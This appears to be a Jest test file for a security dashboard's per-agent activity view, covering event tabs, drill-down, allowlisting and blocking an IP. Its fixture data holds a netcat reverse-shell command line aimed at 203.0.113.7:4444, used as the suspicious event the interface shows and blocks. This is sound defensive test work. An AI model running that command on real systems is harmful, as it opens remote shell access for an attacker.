/**
 * v9.5 Agents → full view → Activity: kinds as tabs, groups of the same kind, drill-down on click,
 * Allow (allowlist drawer pre-filled for this agent) and Block IP with the in-page confirmation.
 *
 *   CI=true npm test -- --watchAll=false src/Response/AgentActivity
 */
import React from "react";
import { fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { MemoryRouter } from "react-router-dom";

import api from "../api/api";
import AgentActivity, { filterGroups, keyParams } from "./AgentActivity";

jest.mock("../api/api", () => ({
  __esModule: true,
  default: { get: jest.fn(), post: jest.fn(), put: jest.fn(), patch: jest.fn(), delete: jest.fn() },
  logout: jest.fn(),
}));

const ok = (data, message = "ok") => Promise.resolve({ data: { status: "success", message, data } });

const NC = { key: { name: "nc", exe: "/usr/bin/nc" }, title: "nc", subtitle: "/usr/bin/nc", events: 5, high: 1, pids: 5, users: ["root"],
  actions_seen: ["started", "stopped"], last_seen: "2026-11-09T10:00:00+00:00",
  actions: { allow: { category: ["process"], process: ["nc"], image: ["/usr/bin/nc"] }, block: { kind: "software", name: "nc", path: "/usr/bin/nc" }, kill: true } };
const OUT = { key: { ip: "203.0.113.7", port: 4444, transport: "tcp", direction: "outbound" }, title: "203.0.113.7:4444", subtitle: "outbound · tcp",
  events: 3, high: 0, processes: ["nc"], last_seen: "2026-11-09T10:00:00+00:00",
  actions: { allow: { category: ["network"], dst_ip: ["203.0.113.7"], dst_port: ["4444"] }, block: { kind: "ip", ip: "203.0.113.7" }, kill: false } };
const DATA = { agent_name: "web01", hours: 24, categories: [
  { key: "process", label: "Processes", events: 5, groups_total: 1, groups: [NC] },
  { key: "network", label: "Network connections", events: 3, groups_total: 1, groups: [OUT] },
  { key: "dns", label: "DNS lookups", events: 0, groups_total: 0, groups: [] },
  { key: "file", label: "Files", events: 0, groups_total: 0, groups: [] },
  { key: "authentication", label: "Logins & authentication", events: 0, groups_total: 0, groups: [] },
  { key: "usb", label: "USB devices", events: 0, groups_total: 0, groups: [] },
] };
const EVENTS = { events: 5, rows: [{ id: 9, timestamp: "2026-11-09T10:00:00+00:00", action: "started", severity: "high", pid: 100, user: "root",
  command_line: "nc -e /bin/sh 203.0.113.7 4444", process_name: "nc", process_executable: "/usr/bin/nc" }],
  facets: { action: [{ value: "started", events: 3 }, { value: "stopped", events: 2 }] } };

beforeEach(() => {
  jest.resetAllMocks();
  api.get.mockImplementation((url) => {
    if (url === "/agents/web01/activity") return ok(DATA);
    if (url === "/agents/web01/activity/events") return ok(EVENTS);
    if (url === "/events/allowlist/options") return ok({ role_can_write: true, agents: [{ name: "web01" }], groups: [], sites: [], catalog: [], raw_ops: ["eq"] });
    if (url === "/response/kill/capability" || url.startsWith("/response")) return ok({});
    return ok({});
  });
  api.post.mockImplementation((url) => {
    if (url === "/events/allowlist/preview") return ok({ events: { "24h": 5, "7d": 9 }, applies_to: "events", capped: false });
    if (url === "/response/block") return ok({}, "1 address blocked");
    return ok({});
  });
});

test("helpers: key params drop empty fields, filter looks at title, path, users and processes", () => {
  expect(keyParams({ name: "nc", exe: null, port: 0, ip: "" })).toEqual({ name: "nc", port: 0 });
  expect(filterGroups([NC, OUT], "root")).toEqual([NC]);
  expect(filterGroups([NC, OUT], "203.0")).toEqual([OUT]);
  expect(filterGroups([NC, OUT], "")).toHaveLength(2);
});

test("kinds as tabs, a group expands to its events with facets, and an event to its fields", async () => {
  render(<MemoryRouter><AgentActivity agentName="web01" agentGroup="linux" /></MemoryRouter>);
  const tab = await screen.findByRole("tab", { name: /Processes/ });
  expect(tab).toHaveAttribute("aria-selected", "true");
  const head = screen.getByRole("button", { name: /nc \/usr\/bin\/nc/ });
  fireEvent.click(head);
  await waitFor(() => expect(api.get).toHaveBeenCalledWith("/agents/web01/activity/events",
    expect.objectContaining({ params: expect.objectContaining({ category: "process", name: "nc", exe: "/usr/bin/nc" }) })));
  expect(await screen.findByText(/nc -e \/bin\/sh/)).toBeInTheDocument();
  expect(screen.getByText("stopped", { selector: ".aa-chip" })).toBeInTheDocument();
  fireEvent.click(screen.getByRole("button", { name: /started pid 100/ }));
  expect(screen.getByText("command line")).toBeInTheDocument();
  expect(screen.getByRole("button", { name: /Block software/ })).toBeInTheDocument();
});

test("Allow opens the allowlist drawer pre-filled for this agent and counts first", async () => {
  render(<MemoryRouter><AgentActivity agentName="web01" agentGroup="linux" /></MemoryRouter>);
  fireEvent.click(await screen.findByRole("button", { name: /nc \/usr\/bin\/nc/ }));
  fireEvent.click(await screen.findByRole("button", { name: /Allow…/ }));
  await waitFor(() => expect(api.post).toHaveBeenCalledWith("/events/allowlist/preview",
    expect.objectContaining({ scope: "agents", scope_agents: ["web01"], matchers: expect.objectContaining({ image: ["/usr/bin/nc"], process: ["nc"] }) }),
    expect.anything()));
  expect(screen.getByDisplayValue("Allow nc on web01")).toBeInTheDocument();
});

test("Block IP on a network group asks in the page, then posts the block", async () => {
  render(<MemoryRouter><AgentActivity agentName="web01" agentGroup="linux" /></MemoryRouter>);
  fireEvent.click(await screen.findByRole("tab", { name: /Network connections/ }));
  fireEvent.click(screen.getByRole("button", { name: /203\.0\.113\.7:4444/ }));
  fireEvent.click(await screen.findByRole("button", { name: /Block 203\.0\.113\.7/ }));
  const box = screen.getByRole("group", { name: "Block 203.0.113.7" });
  expect(api.post).not.toHaveBeenCalledWith("/response/block", expect.anything(), expect.anything());
  fireEvent.click(within(box).getByRole("button", { name: "Apply" }));
  await waitFor(() => expect(api.post).toHaveBeenCalledWith("/response/block",
    expect.objectContaining({ ip: "203.0.113.7", direction: "both", scope: "all" }), expect.anything()));
  expect(await screen.findByText("1 address blocked")).toBeInTheDocument();
});
